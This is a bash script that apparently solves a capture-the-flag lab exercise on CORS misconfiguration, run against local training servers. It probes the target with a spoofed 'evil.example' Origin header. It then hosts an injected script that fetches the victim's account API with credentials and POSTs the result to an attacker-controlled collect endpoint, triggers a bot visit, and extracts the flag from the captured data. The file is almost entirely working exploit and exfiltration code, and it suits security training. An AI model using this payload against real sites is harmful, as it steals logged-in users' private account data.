#!/usr/bin/env bash
# 34 CORS from a Kali terminal: curl with an Origin header shows the reflection + credentials; host a reader page.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001; API=$T/cors/api/account
curl -s -X POST $A/reset >/dev/null
curl -s -D - -o /dev/null -H 'Origin: http://evil.example' $API | grep -i '^access-control'
page="<script>fetch(\"$API\",{credentials:\"include\"}).then(r=>r.text()).then(t=>fetch(\"$A/collect\",{method:\"POST\",body:t}));</script>"
url=$(curl -s -X POST --data-binary "$page" $A/page/cors.html | jq -r .url)
curl -s -G $T/bot/visit --data-urlencode demo=34 --data-urlencode "url=$url" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .body' | tee /tmp/wk/w34
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w34 | head -1)"
